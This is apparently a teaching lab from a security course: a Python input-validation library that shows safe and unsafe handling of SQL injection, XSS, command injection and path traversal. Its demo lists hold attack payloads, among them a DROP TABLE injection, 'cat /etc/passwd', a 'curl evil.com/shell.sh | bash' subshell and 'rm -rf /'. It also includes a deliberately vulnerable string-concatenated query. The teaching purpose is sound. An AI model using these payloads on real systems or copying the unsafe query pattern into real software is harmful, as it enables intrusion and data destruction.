#!/usr/bin/env python3
"""
============================================================================
MODULE 5, LAB 16: Input Validation & Sanitization Library
============================================================================

🎯 OBJECTIVE: Build a reusable input validation library that prevents:
              - SQL Injection
              - Cross-Site Scripting (XSS)
              - Command Injection
              - Path Traversal
              - Email/URL spoofing

💡 WHY THIS MATTERS:
   - Input validation is the FIRST LINE OF DEFENSE
   - Most vulnerabilities stem from trusting user input
   - A pentest report should recommend validation patterns
   - AppSec engineers write and enforce these rules

💡 TEACHING CONCEPT:
   "Validation is about answering: Does this input match what I EXPECT?"
   "Sanitization is about answering: How can I make this input SAFE?"

📝 USAGE:
   python3 16_input_validation.py     (runs all demos)

============================================================================
"""

import re
import html
import sqlite3
import os

# ============================================================================
# SECTION 1: STRING VALIDATION
# ============================================================================

class InputValidator:
    """
    A comprehensive input validation class.
    
    🔍 PENTEST NOTE:
       When testing an app, check if ANY of these validations are missing.
       Each missing check is a potential vulnerability.
    """

    # ── Username validation ──────────────────────────────────────────

    @staticmethod
    def validate_username(username):
        """
        Validate a username: alphanumeric + underscore, 3-20 chars.
        
        ✅ WHAT THIS PREVENTS:
           - SQL injection via username fields
           - XSS via username display
           - Null byte injection
           - Unicode homoglyph attacks
        
        🔍 PENTEST CHECK: Try submitting:
           - admin' OR '1'='1
           - <script>alert(1)</script>
           - admin%00
           - аdmin (Cyrillic 'а' instead of Latin 'a')
        """
        if not username or not isinstance(username, str):
            return False, "Username is required"

        # Strip whitespace
        username = username.strip()
        
        # Length check
        if len(username) < 3:
            return False, "Username must be at least 3 characters"
        if len(username) > 20:
            return False, "Username must be 20 characters or less"
        
        # Only allow safe characters: letters, numbers, underscore
        # This regex PREVENTS: SQL injection, XSS, path traversal
        if not re.match(r'^[a-zA-Z0-9_]+$', username):
            return False, "Username can only contain letters, numbers, and underscores"
        
        # Prevent reserved names
        reserved = ['admin', 'root', 'system', 'null', 'undefined', 'administrator']
        if username.lower() in reserved:
            return False, "This username is reserved"
        
        return True, username

    # ── Password validation ──────────────────────────────────────────

    @staticmethod
    def validate_password(password):
        """
        Validate password strength.
        
        ✅ WHAT THIS PREVENTS:
           - Weak/guessable passwords
           - Common password attacks
           - Empty password bypass
        
        🔍 PENTEST CHECK: Try:
           - Empty string
           - 'password123'
           - '        ' (all spaces)
        
        📝 NOTE: NIST SP 800-63B recommends:
           - Minimum 8 characters
           - Check against known breached passwords
           - Don't require special characters (users just add ! at end)
           - DO require length and block common passwords
        """
        if not password or not isinstance(password, str):
            return False, "Password is required"
        
        # Don't strip passwords — spaces should be allowed
        if len(password) < 8:
            return False, "Password must be at least 8 characters"
        if len(password) > 128:
            return False, "Password must be 128 characters or less"
        
        # Check common passwords (in production, use a full breach list)
        common_passwords = [
            'password', 'password123', '123456', '12345678', 'qwerty',
            'abc123', 'monkey', 'letmein', 'dragon', 'admin',
            'welcome', 'login', 'passw0rd', 'master', 'hello',
            'charlie', 'sunshine', 'shadow', 'football', 'baseball',
        ]
        if password.lower() in common_passwords:
            return False, "This password is too common"
        
        # Check complexity
        has_upper = re.search(r'[A-Z]', password)
        has_lower = re.search(r'[a-z]', password)
        has_digit = re.search(r'[0-9]', password)
        has_special = re.search(r'[!@#$%^&*(),.?":{}|<>]', password)
        
        complexity_score = sum(bool(x) for x in [has_upper, has_lower, has_digit, has_special])
        if complexity_score < 3:
            return False, "Password needs uppercase, lowercase, digits, and special characters (3 of 4)"
        
        return True, "Password meets requirements"

    # ── Email validation ─────────────────────────────────────────────

    @staticmethod
    def validate_email(email):
        """
        Validate an email address.
        
        ✅ WHAT THIS PREVENTS:
           - Header injection (email\\r\\nBCC: attacker@evil.com)
           - SQL injection via email fields
           - XSS via email display
           - SMTP injection
        
        🔍 PENTEST CHECK: Try:
           - test@test.com\\r\\nBCC: hacker@evil.com
           - <script>alert(1)</script>@evil.com
           - admin'--@evil.com
        """
        if not email or not isinstance(email, str):
            return False, "Email is required"
        
        email = email.strip().lower()
        
        if len(email) > 254:
            return False, "Email too long"
        
        # Check for CRLF injection (used in email header injection)
        if '\r' in email or '\n' in email:
            return False, "Invalid characters in email"
        
        # Regex pattern for email validation
        # This is simplified — production should use a proper email validation library
        pattern = r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$'
        if not re.match(pattern, email):
            return False, "Invalid email format"
        
        return True, email

    # ── Search query validation ──────────────────────────────────────

    @staticmethod
    def validate_search_query(query):
        """
        Validate and sanitize a search query.
        
        ✅ WHAT THIS PREVENTS:
           - SQL injection via search fields
           - XSS via reflected search terms
           - Command injection
           - LDAP injection
        
        🔍 PENTEST CHECK: Try:
           - ' UNION SELECT * FROM users--
           - <img src=x onerror=alert(1)>
           - $(cat /etc/passwd)
           - *()|&;
        """
        if not query or not isinstance(query, str):
            return False, "Search query is required"
        
        query = query.strip()
        
        if len(query) > 200:
            return False, "Search query too long"
        if len(query) < 1:
            return False, "Search query too short"
        
        # Remove SQL injection patterns
        sql_patterns = [
            r"('|--|;|/\*|\*/|xp_|UNION|SELECT|INSERT|DELETE|UPDATE|DROP|ALTER|CREATE|"
            r"EXEC|EXECUTE|HAVING|ORDER BY|GROUP BY)",
        ]
        for pattern in sql_patterns:
            if re.search(pattern, query, re.IGNORECASE):
                return False, "Potentially dangerous characters in search"
        
        # HTML-encode the output (prevents XSS when reflected)
        safe_query = html.escape(query)
        
        return True, safe_query


# ============================================================================
# SECTION 2: SQL INJECTION PREVENTION
# ============================================================================

class SQLSafeQuery:
    """
    Demonstrates SAFE vs UNSAFE SQL query patterns.
    
    🔍 THIS IS THE MOST IMPORTANT CLASS IN THIS FILE.
    SQL injection is consistently in the OWASP Top 10.
    """

    def __init__(self, db_path=":memory:"):
        self.conn = sqlite3.connect(db_path)
        self.conn.row_factory = sqlite3.Row
        self._setup_demo_table()

    def _setup_demo_table(self):
        """Create a demo table for testing."""
        self.conn.executescript("""
            CREATE TABLE IF NOT EXISTS demo_users (
                id INTEGER PRIMARY KEY,
                username TEXT,
                password TEXT,
                email TEXT,
                role TEXT DEFAULT 'user'
            );
            INSERT OR IGNORE INTO demo_users VALUES (1, 'admin', 'hashed_pw_1', 'admin@test.com', 'admin');
            INSERT OR IGNORE INTO demo_users VALUES (2, 'user1', 'hashed_pw_2', 'user@test.com', 'user');
            INSERT OR IGNORE INTO demo_users VALUES (3, 'test',  'hashed_pw_3', 'test@test.com',  'user');
        """)

    # ── The VULNERABLE way (NEVER DO THIS) ───────────────────────────

    def unsafe_query(self, username):
        """
        ❌ VULNERABLE: String concatenation in SQL.
        
        This is what you find during a pentest. NEVER write code like this.
        """
        # VULNERABLE — user input directly in the query string!
        query = f"SELECT * FROM demo_users WHERE username = '{username}'"
        print(f"  [UNSAFE] Executing: {query}")
        try:
            return self.conn.execute(query).fetchall()
        except Exception as e:
            print(f"  [ERROR] {e}")
            return []

    # ── The SAFE way (ALWAYS DO THIS) ────────────────────────────────

    def safe_query(self, username):
        """
        ✅ SAFE: Parameterized query with ? placeholder.
        
        The database driver handles escaping. Even if the user types:
          admin' OR '1'='1
        It will search for the LITERAL string "admin' OR '1'='1"
        and find nothing.
        """
        query = "SELECT * FROM demo_users WHERE username = ?"
        print(f"  [SAFE] Executing parameterized query with value: {username}")
        try:
            return self.conn.execute(query, (username,)).fetchall()
        except Exception as e:
            print(f"  [ERROR] {e}")
            return []

    def demo_comparison(self):
        """Show the difference between safe and unsafe queries."""
        print("\n" + "=" * 60)
        print("   SQL INJECTION: SAFE vs UNSAFE")
        print("=" * 60)
        
        attack_payloads = [
            "admin",                        # Normal input
            "admin' OR '1'='1",             # Classic SQLi bypass
            "admin' UNION SELECT 1,2,3,4,5--",  # UNION attack
            "'; DROP TABLE demo_users;--",  # Destructive attack
        ]
        
        for payload in attack_payloads:
            print(f"\n{'─' * 50}")
            print(f"  INPUT: {payload}")
            print(f"{'─' * 50}")
            
            print(f"\n  ❌ UNSAFE method:")
            unsafe_results = self.unsafe_query(payload)
            print(f"     Found {len(unsafe_results)} results")
            
            print(f"\n  ✅ SAFE method:")
            safe_results = self.safe_query(payload)
            print(f"     Found {len(safe_results)} results")


# ============================================================================
# SECTION 3: XSS (CROSS-SITE SCRIPTING) PREVENTION
# ============================================================================

class XSSPrevention:
    """
    Demonstrates XSS prevention techniques.
    
    🔍 XSS allows attackers to execute JavaScript in other users' browsers.
    Three types:
      1. Reflected XSS — payload in URL/form is echoed back
      2. Stored XSS    — payload saved to DB, rendered to all users
      3. DOM-based XSS — payload manipulates client-side JavaScript
    """

    @staticmethod
    def unsafe_render(user_input):
        """❌ VULNERABLE: Renders user input as-is."""
        return f"<div>Welcome, {user_input}!</div>"

    @staticmethod
    def safe_render(user_input):
        """
        ✅ SAFE: HTML-escape all user input before rendering.
        
        html.escape() converts:
          < → &lt;    > → &gt;    & → &amp;
          ' → &#x27;  " → &quot;
        
        The browser displays these as text, NOT as HTML/JavaScript.
        """
        safe_input = html.escape(user_input, quote=True)
        return f"<div>Welcome, {safe_input}!</div>"

    @staticmethod
    def content_security_policy():
        """
        ✅ CSP header — Second layer of XSS defense.
        
        Even if an attacker injects a <script> tag, CSP can prevent
        the browser from executing it.
        """
        # This is what you'd set in your web server response headers:
        csp = {
            "Content-Security-Policy": (
                "default-src 'self'; "           # Only load resources from same origin
                "script-src 'self'; "            # Only run scripts from same origin
                "style-src 'self' 'unsafe-inline'; "  # Allow inline styles
                "img-src 'self' data:; "         # Allow images from self and data URIs
                "font-src 'self'; "              # Fonts from self only
                "connect-src 'self'; "           # AJAX only to self
                "frame-ancestors 'none'; "       # Prevent clickjacking
                "form-action 'self'"             # Forms only submit to self
            )
        }
        return csp

    def demo(self):
        """Demonstrate XSS prevention."""
        print("\n" + "=" * 60)
        print("   XSS PREVENTION DEMONSTRATION")
        print("=" * 60)
        
        payloads = [
            "John",                                     # Normal input
            "<script>alert('XSS')</script>",            # Basic XSS
            '<img src=x onerror="alert(1)">',           # Image tag XSS
            "John<br><b>Admin</b>",                     # HTML injection
            '"; alert("XSS"); var x="',                 # JavaScript escape
        ]
        
        for payload in payloads:
            print(f"\n  INPUT: {payload}")
            print(f"  ❌ UNSAFE: {self.unsafe_render(payload)}")
            print(f"  ✅ SAFE:   {self.safe_render(payload)}")


# ============================================================================
# SECTION 4: COMMAND INJECTION PREVENTION
# ============================================================================

class CommandInjectionPrevention:
    """
    🔍 Command injection happens when user input is passed to system commands.
    
    Example: A web app that pings an IP:
      os.system(f"ping -c 1 {user_input}")
    
    Attack: user_input = "8.8.8.8; cat /etc/passwd"
    Result: Executes BOTH commands!
    """

    @staticmethod
    def validate_ip_address(ip_string):
        """
        ✅ Validate that input is actually an IP address.
        
        This is MUCH safer than trying to "sanitize" a shell command.
        """
        if not ip_string or not isinstance(ip_string, str):
            return False, "IP address required"
        
        ip_string = ip_string.strip()
        
        # IPv4 pattern
        ipv4_pattern = r'^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$'
        match = re.match(ipv4_pattern, ip_string)
        
        if not match:
            return False, "Invalid IP address format"
        
        # Each octet must be 0-255
        for octet in match.groups():
            if int(octet) > 255:
                return False, "Invalid IP address (octet > 255)"
        
        return True, ip_string

    @staticmethod
    def validate_filename(filename):
        """
        ✅ Validate filename to prevent path traversal.
        
        🔍 PENTEST CHECK: Try:
           - ../../../etc/passwd
           - ....//....//etc/passwd
           - ..\\..\\windows\\system32\\config\\sam
           - %2e%2e%2f (URL-encoded ../)
           - file.txt%00.jpg (null byte)
        """
        if not filename or not isinstance(filename, str):
            return False, "Filename required"
        
        filename = filename.strip()
        
        # Block path traversal
        if '..' in filename:
            return False, "Path traversal detected"
        
        # Block absolute paths
        if filename.startswith('/') or filename.startswith('\\'):
            return False, "Absolute paths not allowed"
        
        # Block special characters
        if not re.match(r'^[a-zA-Z0-9._-]+$', filename):
            return False, "Invalid characters in filename"
        
        # Block null bytes (can truncate filenames in some languages)
        if '\x00' in filename:
            return False, "Null byte detected"
        
        # Check extension
        allowed_extensions = ['.txt', '.csv', '.json', '.xml', '.pdf', '.png', '.jpg']
        ext = os.path.splitext(filename)[1].lower()
        if ext not in allowed_extensions:
            return False, f"File extension '{ext}' not allowed"
        
        return True, filename

    def demo(self):
        """Demonstrate input validation for system commands."""
        print("\n" + "=" * 60)
        print("   COMMAND INJECTION PREVENTION")
        print("=" * 60)
        
        ip_tests = [
            "192.168.1.1",                      # Valid
            "8.8.8.8; cat /etc/passwd",          # Command injection
            "127.0.0.1 && whoami",               # Command chaining
            "$(curl evil.com/shell.sh | bash)",  # Subshell injection
            "999.999.999.999",                   # Invalid IP
        ]
        
        print("\n  IP Address Validation:")
        for ip in ip_tests:
            valid, result = self.validate_ip_address(ip)
            status = "✅ VALID" if valid else "❌ BLOCKED"
            print(f"    {status}: '{ip}' → {result}")
        
        file_tests = [
            "report.pdf",                        # Valid
            "../../../etc/passwd",               # Path traversal
            "file.txt\x00.jpg",                  # Null byte
            "../../windows/system32/config/sam", # Windows traversal
            "normal_file.csv",                   # Valid
            "file;rm -rf /.txt",                 # Command injection attempt
        ]
        
        print("\n  Filename Validation:")
        for fn in file_tests:
            valid, result = self.validate_filename(fn)
            status = "✅ VALID" if valid else "❌ BLOCKED"
            print(f"    {status}: '{fn}' → {result}")


# ============================================================================
# SECTION 5: COMPREHENSIVE VALIDATION PIPELINE
# ============================================================================

def validate_registration(data):
    """
    Complete registration validation pipeline.
    
    🔍 This is what EVERY registration endpoint should do.
    A pentest should check that ALL of these validations exist.
    """
    errors = []
    validator = InputValidator()
    
    # Validate username
    valid, result = validator.validate_username(data.get("username", ""))
    if not valid:
        errors.append(f"Username: {result}")
    
    # Validate password
    valid, result = validator.validate_password(data.get("password", ""))
    if not valid:
        errors.append(f"Password: {result}")
    
    # Validate email
    valid, result = validator.validate_email(data.get("email", ""))
    if not valid:
        errors.append(f"Email: {result}")
    
    return len(errors) == 0, errors


# ============================================================================
# MAIN — Run all demos
# ============================================================================

def main():
    print("=" * 70)
    print("   🛡️ INPUT VALIDATION & SANITIZATION LAB")
    print("   How to build the DEFENSE that stops the attacks")
    print("=" * 70)

    # ── Demo 1: SQL Safe Queries ──
    sql_demo = SQLSafeQuery()
    sql_demo.demo_comparison()

    # ── Demo 2: XSS Prevention ──
    xss_demo = XSSPrevention()
    xss_demo.demo()

    # ── Demo 3: Command Injection Prevention ──
    cmd_demo = CommandInjectionPrevention()
    cmd_demo.demo()

    # ── Demo 4: Registration Validation ──
    print("\n" + "=" * 60)
    print("   REGISTRATION VALIDATION PIPELINE")
    print("=" * 60)

    test_registrations = [
        {
            "desc": "Valid registration",
            "username": "john_doe",
            "password": "Str0ng!Pass#99",
            "email": "john@example.com"
        },
        {
            "desc": "SQL injection in username",
            "username": "admin' OR '1'='1",
            "password": "Str0ng!Pass#99",
            "email": "john@example.com"
        },
        {
            "desc": "Weak password",
            "username": "johndoe",
            "password": "password123",
            "email": "john@example.com"
        },
        {
            "desc": "XSS in all fields",
            "username": "<script>alert(1)</script>",
            "password": "short",
            "email": "<script>@evil.com"
        },
        {
            "desc": "CRLF injection in email",
            "username": "hacker",
            "password": "Str0ng!Pass#99",
            "email": "test@test.com\r\nBCC: attacker@evil.com"
        },
    ]

    for test in test_registrations:
        print(f"\n  Test: {test['desc']}")
        valid, errors = validate_registration(test)
        if valid:
            print(f"    ✅ PASSED — Registration would be accepted")
        else:
            print(f"    ❌ BLOCKED — {len(errors)} validation errors:")
            for err in errors:
                print(f"       • {err}")

    # ── Summary ──
    print("\n" + "=" * 70)
    print("   📝 KEY TAKEAWAYS")
    print("=" * 70)
    print("""
    1. VALIDATE INPUT:   Check it matches what you expect
    2. SANITIZE OUTPUT:  Escape before rendering (HTML, SQL, etc.)
    3. USE ALLOW-LISTS:  Define what IS allowed, not what ISN'T
    4. PARAMETERIZE SQL: ALWAYS use ? placeholders
    5. ESCAPE HTML:      Use html.escape() or template auto-escaping
    6. VALIDATE SERVER-SIDE: Client-side validation is easily bypassed
    7. LIMIT LENGTH:     Always set max length on inputs
    8. LOG REJECTIONS:   Validation failures may indicate an attack
    """)

    print("=" * 70)
    print("   🎓 STUDENT EXERCISES")
    print("=" * 70)
    print("""
    1. Add phone number validation (formats: +1-555-123-4567, (555) 123-4567)
    2. Add URL validation that blocks JavaScript: URIs
    3. Create a function that validates JSON input for an API
    4. Add credit card number validation (Luhn algorithm)
    5. Modify the registration validation to check for Unicode homoglyphs
    6. Write a regex that blocks LDAP injection characters
    """)


if __name__ == "__main__":
    main()
